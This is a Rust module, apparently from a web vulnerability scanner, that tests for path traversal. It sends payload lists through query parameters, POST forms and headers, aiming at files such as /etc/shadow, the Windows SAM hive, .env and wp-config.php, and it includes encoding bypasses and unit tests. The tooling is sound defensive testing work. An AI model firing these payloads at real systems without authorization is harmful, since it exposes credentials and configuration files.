use async_trait::async_trait;
use regex::Regex;
use reqwest::Client;

use crate::core::scanner::checks::base::targets::extract_all_params;
use crate::core::scanner::checks::VulnerabilityCheck;
use crate::core::scanner::crawler::ScanTarget;
use crate::core::scanner::findings::{Confidence, Evidence, Finding, Severity, VulnerabilityType};
use crate::shared::error::BurpResult;

pub struct PathTraversalCheck;

/// Path traversal payloads for different operating systems
pub const PATH_TRAVERSAL_PAYLOADS: &[(&str, &str)] = &[
    // Basic traversal
    ("../", "Single directory traversal"),
    ("../../", "Double directory traversal"),
    ("../../../", "Triple directory traversal"),
    ("../../../../", "Quadruple directory traversal"),
    ("../../../../../", "Quintuple directory traversal"),
    // Absolute path traversal
    ("/etc/passwd", "Absolute path to passwd"),
    ("/etc/shadow", "Absolute path to shadow"),
    ("/etc/group", "Absolute path to group"),
    ("/etc/hosts", "Absolute path to hosts"),
    ("/etc/motd", "Absolute path to motd"),
    ("/etc/issue", "Absolute path to issue"),
    // Windows paths
    ("..\\..\\", "Windows directory traversal"),
    ("..\\..\\..\\", "Windows double directory traversal"),
    ("C:\\Windows\\win.ini", "Windows system file"),
    (
        "C:\\Windows\\System32\\drivers\\etc\\hosts",
        "Windows hosts file",
    ),
    ("C:\\boot.ini", "Windows boot file"),
    // Null byte injection (legacy)
    ("../%00", "Null byte traversal"),
    ("../%00.txt", "Null byte with extension"),
    // URL encoded traversal
    ("%2e%2e%2f", "URL-encoded ../"),
    ("%2e%2e%5c", "URL-encoded ..\\"),
    ("%252e%252e%255c", "Double URL-encoded ..\\"),
    // Unicode/UTF-8 encoded traversal
    ("..%c0%af", "UTF-8 encoded / (overlong)"),
    ("..%c1%9c", r"UTF-8 encoded \ (overlong)"),
    // Mixed encoding
    ("..%252f", "Mixed encoded / "),
    ("%2e%2e%255c", "Mixed encoded ..\\"),
    // Bypass attempts
    ("....//", "Double dot with slash"),
    ("..../", "Triple dot with slash"),
    ("..\\/", "Mixed backslash and slash"),
    ("/..", "Leading slash traversal"),
    ("\\..\\", "Leading backslash traversal"),
    // Common sensitive files
    ("/.env", "Environment file"),
    ("/.git/config", "Git config"),
    ("/.htaccess", "Apache config"),
    ("/.htpasswd", "Apache password file"),
    ("/wp-config.php", "WordPress config"),
    ("/configuration.php", "Generic config file"),
    ("/settings.ini", "Settings file"),
    ("/backup.zip", "Backup file"),
    ("/backup.sql", "SQL backup"),
    ("/database.sql", "Database dump"),
    // Log files
    ("/var/log/apache2/access.log", "Apache access log"),
    ("/var/log/apache2/error.log", "Apache error log"),
    ("/var/log/nginx/access.log", "Nginx access log"),
    ("/var/log/nginx/error.log", "Nginx error log"),
    // Windows specific sensitive files
    ("C:\\Windows\\System32\\config\\SAM", "Windows SAM database"),
    (
        "C:\\Windows\\System32\\config\\SYSTEM",
        "Windows SYSTEM hive",
    ),
    (
        "C:\\Windows\\System32\\config\\SECURITY",
        "Windows SECURITY hive",
    ),
    (
        "C:\\Windows\\System32\\drivers\\etc\\hosts",
        "Windows hosts file",
    ),
    // Linux specific sensitive files
    ("/proc/self/environ", "Process environment"),
    ("/proc/version", "Kernel version"),
    ("/proc/cpuinfo", "CPU info"),
    ("/proc/meminfo", "Memory info"),
    ("/etc/crontab", "Crontab file"),
    ("/etc/cron.d/", "Cron directory"),
    ("/etc/sudoers", "Sudoers file"),
    ("/etc/ssh/sshd_config", "SSH config"),
];

/// Parameters that might be vulnerable to path traversal
pub const PATH_TRAVERSAL_PARAMS: &[&str] = &[
    "file",
    "filename",
    "path",
    "filepath",
    "doc",
    "document",
    "page",
    "template",
    "module",
    "include",
    "load",
    "read",
    "source",
    "data",
    "url",
    "uri",
    "image",
    "img",
    "photo",
    "picture",
    "avatar",
    "download",
    "export",
    "import",
    "backup",
    "restore",
    "config",
    "configuration",
    "settings",
    "view",
    "show",
    "open",
];

/// File extensions to test
pub const FILE_EXTENSIONS: &[&str] = &[
    ".txt", ".php", ".asp", ".aspx", ".jsp", ".py", ".html", ".htm", ".cfg", ".conf", ".config",
    ".ini", ".inc", ".log", ".bak", ".backup", ".sql", ".db", ".sqlite", ".json", ".xml", ".yaml",
    ".yml",
];

/// Indicators that path traversal was successful — ONLY true file-system content.
/// Common HTML tags and generic words are excluded to prevent false positives.
pub const PATH_TRAVERSAL_SUCCESS_INDICATORS: &[&str] = &[
    // /etc/passwd content
    "root:x:0:0",
    "daemon:x:1:1",
    "bin:x:2:2",
    "sys:x:3:3",
    "mail:x:8:",
    "www-data:x:33:",
    // Directory listing indicators
    "total ",
    "drwxr-xr-x",
    "drwxr-xr-x",
    "-rw-r--r--",
    // Config file content
    "[extensions]",
    "[core]",
    // PHP/ASP source leaking
    "<?php",
    "<?=",
    // Linux-specific file markers
    "KERNELVERSION",
    "PRETTY_NAME",
    "DISTRIB_ID",
    // Error messages that confirm traversal
    "No such file or directory",
    "Permission denied",
    "failed to open stream",
];

#[async_trait]
impl VulnerabilityCheck for PathTraversalCheck {
    fn name(&self) -> &str {
        "path_traversal"
    }

    fn description(&self) -> &str {
        "Detects Path Traversal (Directory Traversal) vulnerabilities"
    }

    fn vulnerability_types(&self) -> Vec<VulnerabilityType> {
        vec![
            VulnerabilityType::InformationDisclosure,
            VulnerabilityType::SensitiveDataExposure,
        ]
    }

    fn needs_params(&self) -> bool {
        true
    }

    async fn check_with_params(
        &self,
        url: &str,
        params: &[String],
        client: &Client,
    ) -> BurpResult<Vec<Finding>> {
        let mut findings = Vec::new();

        // Test each parameter with path traversal payloads
        for param in params {
            for (payload, _description) in PATH_TRAVERSAL_PAYLOADS {
                let test_url = match crate::core::scanner::checks::base::utils::replace_url_param(url, param, payload) {
                    Some(u) => u,
                    None => continue,
                };

                let response = client.get(&test_url).send().await;

                if let Ok(resp) = response {
                    let body = resp.text().await.unwrap_or_default();
                    let body_lower = body.to_lowercase();

                    // Check if the response contains indicators of successful path traversal
                    let is_traversal_successful = PATH_TRAVERSAL_SUCCESS_INDICATORS
                        .iter()
                        .any(|indicator| body_lower.contains(&indicator.to_lowercase()));

                    // Check for common sensitive file content
                    let contains_sensitive_data = body_lower.contains("root:x:0:0")
                        || body_lower.contains("daemon:x:1:1")
                        || body_lower.contains("www-data:");

                    // Check for directory listing
                    let is_directory_listing = body.contains("<title>Index of")
                        || body.contains("Directory listing")
                        || body.contains("Parent Directory");

                    // Must have at least one strong indicator — never flag on status 200 alone
                    if is_traversal_successful
                        || contains_sensitive_data
                        || is_directory_listing
                    {
                        let mut confidence = Confidence::Tentative;
                        let mut severity = Severity::Medium;

                        // Increase confidence and severity based on what we found
                        if contains_sensitive_data {
                            confidence = Confidence::Certain;
                            severity = Severity::Critical;
                        } else if is_directory_listing || is_traversal_successful {
                            confidence = Confidence::Firm;
                            severity = Severity::High;
                        }

                        findings.push(
                            Finding::new(
                                VulnerabilityType::InformationDisclosure,
                                severity,
                                confidence,
                                format!("Path Traversal vulnerability in parameter '{}'", param),
                                url.to_string(),
                                Evidence {
                                    request: format!("GET {}?{}={}", url, param, payload),
                                    response: "Path traversal payload executed or file accessed".to_string(),
                                    response_snippet: Some(body.clone()),
                                    payload: Some(payload.to_string()),
                                    highlighting: None,
                                },
                            )
                            .with_description(&format!(
                                "The parameter '{}' appears to be vulnerable to path traversal. \
                                 The payload '{}' was executed or a file was accessed successfully. \
                                 This allows attackers to read arbitrary files on the server.",
                                param, payload
                            ))
                            .with_remediation(
                                "Never use user input directly in file system operations. \
                                 Use allowlists for permitted files and directories. \
                                 Canonicalize paths to resolve .. and . components. \
                                 Use chroot or containerization to restrict file system access. \
                                 Validate that resolved paths are within the intended directory.",
                            )
                            .with_cwe("CWE-22")
                            .with_cvss(8.6),
                        );
                        // Only report once per parameter with the most severe finding
                        break;
                    }
                }
            }
        }

        // Test for path traversal in POST body
        findings.extend(self.check_post_body_traversal(url, params, client).await?);

        // Test for path traversal via headers
        findings.extend(self.check_header_traversal(url, client).await?);

        // Test for path traversal with file extensions
        findings.extend(self.check_with_extensions(url, params, client).await?);

        Ok(findings)
    }

    async fn check_with_target(
        &self,
        target: &ScanTarget,
        params: &[String],
        client: &Client,
    ) -> BurpResult<Vec<Finding>> {
        let params = if params.is_empty() {
            url::Url::parse(&target.url)
                .map(|u| u.query_pairs().map(|(k, _)| k.to_string()).collect())
                .unwrap_or_default()
        } else {
            params.to_vec()
        };
        self.check_with_params(&target.url, &params, client).await
    }

    async fn check(&self, url: &str, client: &Client) -> BurpResult<Vec<Finding>> {
        let params = extract_all_params(url, None);
        self.check_with_params(url, &params, client).await
    }
}

impl PathTraversalCheck {
    /// Check for path traversal in POST body
    async fn check_post_body_traversal(
        &self,
        url: &str,
        _params: &[String],
        client: &Client,
    ) -> BurpResult<Vec<Finding>> {
        let mut findings = Vec::new();

        // Try to find a form on the page first
        let response = client.get(url).send().await;
        if let Ok(resp) = response {
            let body = resp.text().await.unwrap_or_default();

            // Look for forms that might be vulnerable
            if let Some(form_action) = extract_first_form_action(&body) {
                // Try to submit with path traversal payloads
                for (payload, _description) in PATH_TRAVERSAL_PAYLOADS {
                    let form_data = [("file", payload)];
                    let form_action = form_action.clone();

                    let post_response = client.post(&form_action).form(&form_data).send().await;

                    if let Ok(post_resp) = post_response {
                        let post_body = post_resp.text().await.unwrap_or_default();
                        let post_body_lower = post_body.to_lowercase();

                        let is_traversal_successful = PATH_TRAVERSAL_SUCCESS_INDICATORS
                            .iter()
                            .any(|indicator| post_body_lower.contains(&indicator.to_lowercase()));

                        if is_traversal_successful {
                            let form_action_clone = form_action.clone();
                            findings.push(
                                Finding::new(
                                    VulnerabilityType::InformationDisclosure,
                                    Severity::High,
                                    Confidence::Firm,
                                    format!("Path Traversal in POST body at {}", form_action_clone),
                                    form_action_clone,
                                    Evidence {
                                        request: format!(
                                            "POST {} with payload: {}",
                                            form_action, payload
                                        ),
                                        response: "Path traversal successful in POST body"
                                            .to_string(),
                                        response_snippet: Some(post_body.clone()),
                                        payload: Some(payload.to_string()),
                                        highlighting: None,
                                    },
                                )
                                .with_description(&format!(
                                    "Path traversal vulnerability detected in POST body at {}. \
                                     Payload '{}' was executed successfully.",
                                    form_action, payload
                                ))
                                .with_remediation(
                                    "Validate and sanitize all POST body parameters. \
                                     Use allowlists for permitted file paths. \
                                     Canonicalize paths to resolve traversal sequences.",
                                )
                                .with_cwe("CWE-22")
                                .with_cvss(8.6),
                            );
                            break;
                        }
                    }
                }
            }
        }

        Ok(findings)
    }

    /// Check for path traversal via headers — compare against baseline to avoid FPs.
    async fn check_header_traversal(&self, url: &str, client: &Client) -> BurpResult<Vec<Finding>> {
        let mut findings = Vec::new();

        // Get baseline response without malicious headers
        let baseline_body = match client.get(url).send().await {
            Ok(resp) => resp.text().await.unwrap_or_default(),
            Err(_) => return Ok(findings),
        };

        let headers_to_test = &[
            "User-Agent",
            "Referer",
            "X-Forwarded-For",
            "X-Forwarded-Host",
            "Host",
            "Origin",
            "Cookie",
            "X-File-Path",
            "X-Document-Path",
        ];

        for header_name in headers_to_test {
            for (payload, _) in PATH_TRAVERSAL_PAYLOADS {
                let mut headers = reqwest::header::HeaderMap::new();
                headers.insert(
                    reqwest::header::HeaderName::from_bytes(header_name.as_bytes()).unwrap(),
                    reqwest::header::HeaderValue::from_str(payload).unwrap(),
                );

                let response = client.get(url).headers(headers).send().await;

                if let Ok(resp) = response {
                    let body = resp.text().await.unwrap_or_default();

                    // Response must DIFFER from baseline — same body means header is ignored
                    if body == baseline_body {
                        continue;
                    }

                    let body_lower = body.to_lowercase();

                    let is_traversal_successful = PATH_TRAVERSAL_SUCCESS_INDICATORS
                        .iter()
                        .any(|indicator| body_lower.contains(&indicator.to_lowercase()));

                    // Also detect if the payload itself was reflected (potential log injection)
                    let is_reflected = body.contains(payload) && !baseline_body.contains(payload);

                    if is_traversal_successful || is_reflected {
                        findings.push(
                            Finding::new(
                                VulnerabilityType::InformationDisclosure,
                                Severity::High,
                                Confidence::Tentative,
                                format!("Path Traversal via header '{}'", header_name),
                                url.to_string(),
                                Evidence {
                                    request: format!(
                                        "GET {} with header {}: {}",
                                        url, header_name, payload
                                    ),
                                    response: "Response differs from baseline and contains traversal indicators".to_string(),
                                    response_snippet: Some(body.clone()),
                                    payload: Some(payload.to_string()),
                                    highlighting: None,
                                },
                            )
                            .with_description(&format!(
                                "Path traversal vulnerability detected via header '{}'. \
                                 The payload '{}' caused the response to differ from baseline and contains file-system content.",
                                header_name, payload
                            ))
                            .with_remediation(
                                "Never use HTTP headers directly in file system operations. \
                                 Validate and sanitize all header values. \
                                 Use allowlists for permitted values.",
                            )
                            .with_cwe("CWE-22")
                            .with_cvss(8.6),
                        );
                        break;
                    }
                }
            }
        }

        Ok(findings)
    }

    /// Check path traversal with various file extensions
    async fn check_with_extensions(
        &self,
        url: &str,
        params: &[String],
        client: &Client,
    ) -> BurpResult<Vec<Finding>> {
        let mut findings = Vec::new();

        // For each parameter, try common traversal payloads with different extensions
        for param in params {
            for extension in FILE_EXTENSIONS {
                let traversal_payload = "../../../../etc/passwd";
                let payload = format!("{}{}", traversal_payload, extension);

                let test_url = match crate::core::scanner::checks::base::utils::replace_url_param(url, param, &payload) {
                    Some(u) => u,
                    None => continue,
                };

                let response = client.get(&test_url).send().await;

                if let Ok(resp) = response {
                    let body = resp.text().await.unwrap_or_default();

                    // Check if we got file content
                    if !body.is_empty() && body != "File not found" && body != "Not found" {
                        // Check if this looks like actual file content (not a normal HTML page)
                        let is_file_content = body.contains("root:x:")
                            || (body.starts_with("<?") && !body.contains("<html"));
                        if is_file_content {
                            findings.push(
                                Finding::new(
                                    VulnerabilityType::InformationDisclosure,
                                    Severity::High,
                                    Confidence::Firm,
                                    format!("Path Traversal with extension '{}' in parameter '{}'", extension, param),
                                    url.to_string(),
                                    Evidence {
                                        request: format!("GET {}?{}={}", url, param, payload),
                                        response: "File accessed with extension".to_string(),
                                        response_snippet: Some(body.clone()),
                                        payload: Some(payload),
                                        highlighting: None,
                                    },
                                )
                                .with_description(&format!(
                                    "Path traversal vulnerability detected with extension '{}' in parameter '{}'. \
                                     File content was returned.",
                                    extension, param
                                ))
                                .with_remediation(
                                    "Validate file extensions. Use allowlists for permitted extensions. \
                                     Never allow user input to control file paths directly.",
                                )
                                .with_cwe("CWE-22")
                                .with_cvss(8.6),
                            );
                            break;
                        }
                    }
                }
            }
        }

        Ok(findings)
    }
}

/// Extract the action URL from the first form in HTML
fn extract_first_form_action(html: &str) -> Option<String> {
    let form_regex = Regex::new(r#"(?i)<form\s+[^>]*action\s*=\s*["']([^"']*)["']"#).unwrap();
    form_regex
        .captures(html)
        .and_then(|cap| cap.get(1))
        .map(|m| m.as_str().to_string())
}

/// Normalize a path to resolve .. and . components
pub fn normalize_path(path: &str) -> String {
    let components: Vec<&str> = path.split('/').collect();
    let mut result = Vec::new();
    let starts_with_slash = path.starts_with('/');

    for component in components {
        match component {
            "" | "." => {
                // Skip empty and current directory
            }
            ".." => {
                // Go up one directory
                if !result.is_empty() {
                    result.pop();
                }
            }
            _ => {
                result.push(component);
            }
        }
    }

    let mut normalized = result.join("/");
    if starts_with_slash && !normalized.starts_with('/') {
        normalized = "/".to_string() + &normalized;
    }
    normalized
}

/// Check if a path contains traversal sequences
pub fn contains_traversal_sequences(path: &str) -> bool {
    let traversal_patterns = &[r#"\.\./"#, r#"\.\.\\"#, r#"\.\."#];

    for pattern in traversal_patterns {
        if Regex::new(pattern).unwrap().is_match(path) {
            return true;
        }
    }
    false
}

/// Check if a path is trying to traverse outside the base directory
pub fn is_traversal_outside_base(path: &str, base: &str) -> bool {
    let base_normalized = normalize_path(base);

    // Count the number of .. sequences
    let dot_dot_count = path.matches("..").count();

    // Check if path starts with .. or has more .. than the base depth
    path.starts_with("..") || dot_dot_count > base_normalized.matches('/').count()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn path_traversal_check_name_and_description() {
        let check = PathTraversalCheck;
        assert_eq!(check.name(), "path_traversal");
        assert!(!check.description().is_empty());
    }

    #[test]
    fn path_traversal_check_vulnerability_types() {
        let check = PathTraversalCheck;
        let types = check.vulnerability_types();
        assert_eq!(types.len(), 2);
        assert!(types.contains(&VulnerabilityType::InformationDisclosure));
        assert!(types.contains(&VulnerabilityType::SensitiveDataExposure));
    }

    #[test]
    fn path_traversal_check_needs_params() {
        let check = PathTraversalCheck;
        assert!(check.needs_params());
    }

    #[test]
    fn normalize_path_basic() {
        assert_eq!(normalize_path("/a/b/../c"), "/a/c");
        assert_eq!(normalize_path("/a/./b"), "/a/b");
        assert_eq!(normalize_path("/a//b"), "/a/b");
    }

    #[test]
    fn normalize_path_complex() {
        assert_eq!(normalize_path("/a/b/c/../../d"), "/a/d");
        assert_eq!(normalize_path("/a/../.."), "/");
        assert_eq!(normalize_path("a/b/../c"), "a/c");
    }

    #[test]
    fn contains_traversal_sequences_true() {
        assert!(contains_traversal_sequences("../file"));
        assert!(contains_traversal_sequences("..\\file"));
        assert!(contains_traversal_sequences("a/../../b"));
    }

    #[test]
    fn contains_traversal_sequences_false() {
        assert!(!contains_traversal_sequences("file.txt"));
        assert!(!contains_traversal_sequences("a/b/c"));
    }

    #[test]
    fn is_traversal_outside_base_true() {
        assert!(is_traversal_outside_base("../../etc/passwd", "/var/www"));
        assert!(is_traversal_outside_base("../file", "/var/www"));
    }

    #[test]
    fn is_traversal_outside_base_false() {
        assert!(!is_traversal_outside_base("file.txt", "/var/www"));
        assert!(!is_traversal_outside_base("subdir/file.txt", "/var/www"));
    }

    #[test]
    fn extract_first_form_action_basic() {
        let html = r#"<form action="/submit" method="post"></form>"#;
        assert_eq!(extract_first_form_action(html), Some("/submit".to_string()));
    }

    #[test]
    fn extract_first_form_action_no_form() {
        let html = r#"<div>No form here</div>"#;
        assert_eq!(extract_first_form_action(html), None);
    }

    #[test]
    fn path_traversal_payloads_include_common() {
        assert!(PATH_TRAVERSAL_PAYLOADS.iter().any(|(p, _)| *p == "../"));
        assert!(PATH_TRAVERSAL_PAYLOADS
            .iter()
            .any(|(p, _)| *p == "/etc/passwd"));
        assert!(PATH_TRAVERSAL_PAYLOADS
            .iter()
            .any(|(p, _)| *p == "..\\..\\"));
    }

    #[test]
    fn path_traversal_params_include_common() {
        assert!(PATH_TRAVERSAL_PARAMS.contains(&"file"));
        assert!(PATH_TRAVERSAL_PARAMS.contains(&"path"));
        assert!(PATH_TRAVERSAL_PARAMS.contains(&"filename"));
    }

    #[test]
    fn file_extensions_include_common() {
        assert!(FILE_EXTENSIONS.contains(&".txt"));
        assert!(FILE_EXTENSIONS.contains(&".php"));
        assert!(FILE_EXTENSIONS.contains(&".html"));
    }
}
